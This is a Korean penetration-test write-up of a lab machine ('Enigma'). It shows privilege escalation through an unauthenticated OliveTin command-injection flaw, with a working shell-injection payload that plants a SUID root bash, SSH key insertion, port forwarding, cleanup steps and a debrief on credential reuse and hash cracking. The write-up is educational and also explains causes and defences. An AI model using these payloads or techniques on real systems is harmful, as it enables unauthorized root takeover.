> **1337 포트가 수상한 이유 (4가지 근거)**
> 1. **비표준 고포트**: 22·80·3306 같은 표준 서비스 포트가 아니다. 운영자가 의도적으로 띄운 커스텀 애플리케이션일 가능성이 높다.
> 2. **localhost 전용 바인딩(`127.0.0.1`)**: 외부 nmap 전체 포트 스캔에 전혀 잡히지 않았다. 즉 외부에 숨겨진 서비스이며, 내부 발판을 확보한 지금에서야 보인다.
> 3. **웹(80)과 별개의 HTTP 서비스**: 이미 nginx(80)가 OpenSTAManager를 서빙 중인데 1337에 또 다른 HTTP 응답이 존재한다. 관리/운영용 보조 인터페이스일 개연성이 크다.
> 4. **권한 상승 관점의 경험칙**: "외부에 노출하지 않았으니 보안을 느슨하게 둬도 된다"는 가정 하에 설정된 내부 서비스는 인증 누락·과도한 권한으로 구동되는 경우가 많다. 특히 root로 구동되는 운영 도구라면 즉시 권한 상승 벡터가 된다.
>
> 이에 따라 `curl -i 127.0.0.1:1337`로 서비스 정체를 확인하기로 하였다.

```
#curl -i 로 127.0.0.1:1337 내용 확인
curl -i 127.0.0.1:1337
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  2371  100  2371    0     0  27408      0 --:--:-- --:--:-- --:--:-- 27252
HTTP/1.1 200 OK
Accept-Ranges: bytes
Content-Length: 2371
Content-Type: text/html; charset=utf-8
Last-Modified: Wed, 04 Mar 2026 09:48:38 GMT
Date: Wed, 16 Dec 2026 09:21:43 GMT

<!DOCTYPE html>

<html lang = "en">
        <head>
                <meta charset = "UTF-8" />
                <meta name = "viewport" content = "width=device-width, initial-scale=1.0" />
                <meta name = "description" content = "Give safe and simple access to predefined shell commands from a web interface." />

                <title>OliveTin</title>


                <link rel = "shortcut icon" type = "image/png" href = "/assets/OliveTinLogo-jRx-Gghe.png" />

                <link rel = "apple-touch-icon" sizes="57x57" href="/assets/OliveTinLogo-57px-B3yOXIxP.png" />
                <link rel = "apple-touch-icon" sizes="120x120" href="/assets/OliveTinLogo-120px-BZ3kS-xp.png" />
                <link rel = "apple-touch-icon" sizes="180x180" href="/assets/OliveTinLogo-180px-DBoTqUbn.png" />

                <base href = "/" />
                <script type="module" crossorigin src="/assets/index-Cr_VwSNJ.js"></script>
                <link rel="stylesheet" crossorigin href="/assets/index-BzcwB5yK.css">
        </head>

        <body>
                <slot id = "app" />

                <noscript>
                        <div class = "error">Sorry, JavaScript is required to use OliveTin.</div>
                </noscript>
                ...
        </body>
</html>
```

> **분석:** 응답의 `<meta description>`("Give safe and simple access to predefined shell commands from a web interface.")와 `<title>OliveTin</title>`을 통해 해당 서비스가 **OliveTin**임을 식별하였다. OliveTin은 설정 파일(`/etc/OliveTin/config.yaml`)에 정의된 셸 명령을 웹 버튼으로 실행하는 도구다. 설정 파일을 분석한 결과 **명령 주입이 가능**하다고 판단하였으며, 근거는 다음과 같다.
>
> **(1) 인증이 비활성화되어 있다**
> ```yaml
> authRequireGuestsToLogin: false     # 게스트가 로그인 없이 사용 가능
> defaultPermissions:
>   exec: true                        # 게스트에게 "실행" 권한 부여
> ```
> → 인증 없이 누구나 액션을 실행할 수 있다. UI에 접근만 하면 바로 명령 실행이 가능하다.
>
> **(2) `Backup Database` 액션이 사용자 입력을 셸 명령에 직접 삽입한다**
> {% raw %}
> ```yaml
> - title: Backup Database
>   shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
>   arguments:
>     - name: db_user
>       type: ascii_identifier     # [a-zA-Z0-9_]만 허용 → 주입 불가
>     - name: db_pass
>       type: password             # ← 검증 없음, 임의 문자 허용
>     - name: db_name
>       type: ascii_identifier     # 주입 불가
> ```
>
> **(3) 인자 타입별 검증 차이가 취약점의 본질**
> OliveTin은 인자 `type`으로 입력을 필터링한다. `ascii_identifier`·`int`는 특수문자를 차단하지만, `password` 타입은 "비밀번호에는 특수문자가 들어갈 수 있다"는 이유로 검증을 하지 않는다. 그런데 이 `db_pass`가 셸 명령에서 작은따옴표 안(`-p'{{ db_pass }}'`)에 위치한다. 따라서 값에 `'`를 포함시키면 인용 구문을 탈출하고 `;` 뒤에 임의 명령을 연결할 수 있다.
> {% endraw %}
>
> **결론:** ① 인증 없이 실행 가능 + ② 검증 없는 `password` 인자가 ③ 셸 명령의 따옴표 내부에 삽입되는 구조 → 인증되지 않은 OS 명령 주입(CWE-78)이 성립한다. 더불어 `ps -ef`에서 OliveTin이 **root로 구동** 중임을 확인하였으므로, 주입된 명령은 root 권한으로 실행된다. 이후 안정적인 TTY 셸 및 OliveTin UI 접근을 위해 SSH 키 기반 접속 + 포트포워딩을 구성하였다.

```
#ssh 비밀번호 로그인 실패
ssh -L 1337:127.0.0.1:1337 haris@10.129.150.116
haris@10.129.150.116: Permission denied (publickey).

#공개키 생성 후 삽입
ssh-keygen -t ed25519 -f ./haris_public -N "" 
Generating public/private ed25519 key pair.
Your identification has been saved in ./haris_public
Your public key has been saved in ./haris_public.pub
The key fingerprint is:
SHA256:752+h5zqP6S7JYFqtzL1fEXhFgc2kOXOL6fMjPeaObA laika@laika

cat haris_public.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF43thU94ki6ij0WlpV/AgNrnyn5Jev5Sx27TtYG6jE5

#haris_nc 터미널에서 ssh키 생성
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF43thU94ki6ij0WlpV/AgNrnyn5Jev5Sx27TtYG6jE5' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
cat ~/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF43thU94ki6ij0WlpV/AgNrnyn5Jev5Sx27TtYG6jE5

#터미널에서 ssh로 로그인 포트포워딩 및 성공
ssh -i ./haris_public -L 4001:127.0.0.1:1337 haris@10.129.150.116
Last login: Wed Dec 16 09:59:21 2026 from 10.10.14.109
haris@enigma:~$
```

> **분석:** OliveTin(1337)은 `127.0.0.1`에만 바인딩되어 있어 공격자 호스트에서 직접 접근할 수 없다. 이를 우회하기 위해 **SSH 로컬 포트포워딩(`-L`)**으로 터널을 구성하였다.
>
> **`-L` 옵션 구조**: `-L [로컬포트]:[목적지주소]:[목적지포트]`
> ```
> -L 4001 : 127.0.0.1 : 1337
>    ①          ②          ③
> ```
> - ① `4001` — 공격자 호스트(Kali)에서 새로 여는 포트 (임의 지정 가능)
> - ② `127.0.0.1` — 대상 서버 입장에서 본 목적지 주소 (대상의 localhost)
> - ③ `1337` — 그 목적지 포트 (OliveTin)
>
> **동작 원리**
> ```
> [Kali 브라우저] http://127.0.0.1:4001
>         │
>         │  SSH 암호화 터널 (haris 세션)
>         ▼
> [Enigma] 127.0.0.1:1337  (OliveTin)
> ```
> 공격자가 자신의 `127.0.0.1:4001`에 접속하면, SSH 클라이언트가 그 트래픽을 터널로 보내고 대상 서버의 SSH 데몬이 대상 내부에서 `127.0.0.1:1337`로 연결을 생성한다. 따라서 OliveTin 입장에서는 "자기 자신(localhost)에서 들어온 접속"으로 보여, localhost 바인딩 제한을 그대로 우회한다.
>
> **왜 비밀번호가 아닌 키를 썼는가**: 대상 SSH는 `PasswordAuthentication no`로 공개키 인증만 허용한다(`Permission denied (publickey)`). 따라서 haris 셸에서 공격자 공개키를 `~/.ssh/authorized_keys`에 삽입한 뒤 대응 개인키로 접속하였다. 이로써 ⓐ 불안정한 리버스 셸을 안정적인 SSH 세션(TTY)으로 대체하고, ⓑ 포트포워딩 터널을 동시에 확보하였다.

OliveTin port forward 접속 화면
![](/assets/img/enigma/21_olivetin_port_fwd_web.png)

백업 데이터베이스 pass에 인젝션 입력
![](/assets/img/enigma/22_olivetin_bck_injection.png)
```
#Injection 내용
x'; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; echo '
```

결과
![](/assets/img/enigma/23_olivetin_bck_injection_result.png)

> **분석:** `Backup Database` 액션의 `db_pass` 필드에 페이로드를 입력하고 실행한 결과, 아래 출력이 반환되었다. **출력에 나타난 두 개의 에러는 "공격 실패"가 아니라, 주입된 명령이 정상 실행되었다는 증거**다.
>
> **치환 후 실제 실행된 명령** (기본값 `db_user=backup_svc`, `db_name=production`):
> ```bash
> mysqldump -u backup_svc -p'x'; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; echo '' production > /opt/backups/backup.sql
> ```
>
> **출력 해석 — 셸은 `;`로 구분된 명령을 앞의 실패와 무관하게 순차 실행한다:**
>
> | 실행 조각 | 결과 | 출력 |
> |---|---|---|
> | `mysqldump -u backup_svc -p'x'` | 실패(의도됨) | `Usage: mysqldump...` (DB 인자 없음) |
> | `cp /bin/bash /tmp/rootbash` | **성공(무출력)** | — |
> | `chmod +s /tmp/rootbash` | **성공(무출력)** | — |
> | `echo '' production > /opt/backups/backup.sql` | 실패(무관) | `Directory nonexistent` |
>
> **핵심 포인트**
> 1. **`mysqldump` Usage 에러 = 따옴표 탈출 성공의 증거.** 페이로드 첫 `x'`가 템플릿의 여는 따옴표를 닫아, mysqldump는 `-p'x'`까지만 인자로 받고 데이터베이스명을 받지 못했다. 즉 명령이 정확히 의도한 지점에서 분리되었다.
> 2. **가운데 두 명령(`cp`, `chmod`)은 성공 시 무출력.** 에러 메시지가 없다는 것이 조용히 실행되었다는 뜻이다.
> 3. **마지막 `Directory nonexistent`는 무관한 잔여 에러.** 원래 템플릿의 `> /opt/backups/backup.sql` 리다이렉션이 남아 echo 단계에서 실패했을 뿐, 공격 목표(SUID bash 생성)와 무관하다.

```
#루트 권한 획득
haris@enigma:~$ ls -la /tmp/rootbash
-rwsr-sr-x 1 root root 1446024 Dec 16 10:02 /tmp/rootbash    <--[SUID 비트, 소유자 root]

#권한 고정 및 id 확인
haris@enigma:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1000(haris) gid=1000(haris) euid=0(root) egid=0(root) groups=0(root),100(users),1000(haris)    <--[euid=0]

#root 폴더 이동
rootbash-5.2# cd /
rootbash-5.2# ls
bin                boot   dev  home  lib.usr-is-merged  lost+found  mnt  proc  run   sbin.usr-is-merged  srv  tmp  var
bin.usr-is-merged  cdrom  etc  lib   lib64              media       opt  root  sbin  snap                sys  usr
rootbash-5.2# cd root
rootbash-5.2# ls
root.txt

#root flag 획득
rootbash-5.2# cat root.txt
<root flag 내용>
```

> **권한 상승 기법:** 명령 주입으로 `/bin/bash`를 `/tmp/rootbash`로 복사하고 SUID 비트를 부여하였다. SUID 비트가 설정된 실행 파일은 실행 시 프로세스의 유효 사용자 ID(euid)가 파일 소유자(root)로 설정된다. OliveTin이 root로 실행되므로 생성된 복사본의 소유자도 root이며, 여기에 SUID가 붙으면 누가 실행하든 root 권한으로 동작한다.
>
> `/tmp/rootbash -p` 실행 시 `id` 출력은 `euid=0(root)`로, root 권한이 유효하다. `-p`(privileged) 옵션이 핵심인데, 이 옵션이 없으면 bash는 보안상 euid를 실제 uid(haris)로 강등(drop)한다. `-p`는 상승된 권한을 유지시켜 root 셸을 보장한다.
>
> **원인:**
> 1. **최소 권한 원칙(Least Privilege) 위반** — 운영 편의 도구(OliveTin)를 root로 구동. 명령 주입 한 건이 곧바로 시스템 전체 장악으로 직결되었다.
> 2. **인증 부재** — `authRequireGuestsToLogin: false` + 게스트 `exec: true`로, 내부 접근자라면 누구나 인증 없이 액션을 실행할 수 있었다.
> 3. **입력 검증 부재** — `password` 타입 인자를 셸 명령 문자열에 직접 보간(interpolation)하여 명령 주입을 허용했다.

**Proof:**

```
$ cat user.txt / local.txt
[실행 후 작성 — user 플래그 값 삽입]

$ cat root.txt / proof.txt
[실행 후 작성 — root 플래그 값 삽입]
```

### 2.4 Report – House Cleaning

평가 과정에서 대상 시스템에 생성·수정한 산출물을 모두 원복하였다. 실무 engagement에서는 정리 이전에 수행 내역 전체를 기록하는 것을 원칙으로 한다.

| 생성/수정 항목 | 위치 | 정리 조치 |
|---|---|---|
| SUID root bash (백도어) | `/tmp/rootbash` | `rm -f /tmp/rootbash` — **최우선**(잔존 시 누구나 root 획득 가능) |
| 공격자 공개키 | `haris:~/.ssh/authorized_keys` | 삽입한 키 라인만 제거 (기존 항목 보존) |
| 명령 실행 흔적 | `~/.bash_history` 등 | 세션 종료 전 정리 |

> **지속성/횡적 이동 수행 여부:** 평가 범위 내 단일 호스트 권한 상승이 목적이며, 영구 백도어·추가 계정 생성·타 호스트로의 횡적 이동은 수행하지 않았다. 삽입한 SSH 키는 접근 안정화를 위한 임시 수단으로, 정리 단계에서 제거하였다.

생성된 ssh키 삭제
![](/assets/img/enigma/24_cleaning_ssh_key.png)
bash history 삭제
![](/assets/img/enigma/25_haris_history.png)
 rootbash 삭제
![](/assets/img/enigma/26_root_bash.png)

---

## Debrief (참고용)

- **NFS 설정 오류 악용**: `showmount -e`로 export 목록을 확인하면 인증 없이 마운트 가능한 공유를 식별할 수 있다. 접근 제한이 `*`(전체 공개)인 공유는 초기 자격증명 유출의 단골 경로다. `mount -o nolock`으로 잠금 협상을 생략해 읽기 전용 열거의 안정성을 높였다. (방어: export 대상 IP 제한, `root_squash`, 민감 파일 미게시)
- **자격증명 재사용 / 패스워드 스프레이**: 하나의 비밀번호(`Enigma2024!`)가 kevin → sarah로 통했다. 확보한 자격증명은 모든 사용자·서비스에 교차 시도하는 것이 효과적이다. (방어: 계정별 고유 비밀번호, 재사용 탐지)
- **메일 프로토콜 수동 상호작용**: 평문 포트(110/143)가 `PRIVACYREQUIRED`로 막히면, `openssl s_client`(993) 또는 `curl imaps://`로 TLS 채널에서 직접 IMAP 명령(`LIST`, `SELECT`, `FETCH`)을 실행해 메일함을 덤프할 수 있다.
- **vhost와 `/etc/hosts`**: `.htb`는 공인 DNS에 없고, nginx가 `Host` 헤더 기반 가상 호스트로 동작하므로 호스트명의 로컬 등록이 필수다. "DNS 등록"이 아니라 로컬 이름 해석 + 올바른 Host 헤더 전송이 목적임을 구분해야 한다.
- **비밀번호 해시 크래킹**: `zz_users`에서 추출한 bcrypt 해시(`$2y$`)를 `john`과 rockyou 사전으로 크랙(`haris:bestfriends`). bcrypt는 느린 해시라 역산이 불가능하며 사전 공격이 유일한 현실적 경로다.
- **횡적 이동(lateral movement)**: 크랙한 비밀번호로 `su haris` → 서비스 계정(`www-data`)에서 실사용자(uid 1000)로 전환, user 플래그 확보.
- **내부 서비스 열거**: `ss -tlnp`로 localhost 전용 서비스(1337)를 발견. 외부 스캔에 안 잡히는 내부 서비스가 권한 상승의 핵심인 경우가 많다. 바인딩 주소(`0.0.0.0` vs `127.0.0.1`) 구분이 관건.
- **SSH 로컬 포트포워딩(터널링)**: `-L`로 localhost 바인딩 서비스를 공격자 호스트로 끌어와 외부 접근 제한을 우회.
- **OS 명령 주입(CWE-78)**: 검증되지 않은 입력이 셸 명령에 보간될 때, 따옴표 탈출 + 명령 구분자(`;`)로 임의 명령을 실행. (방어: 배열 인자 전달, 이스케이프, 셸 미경유 실행)
- **SUID 바이너리 권한 상승**: root가 생성한 bash 복사본에 SUID 부여 → `-p`로 euid 유지 → root 셸.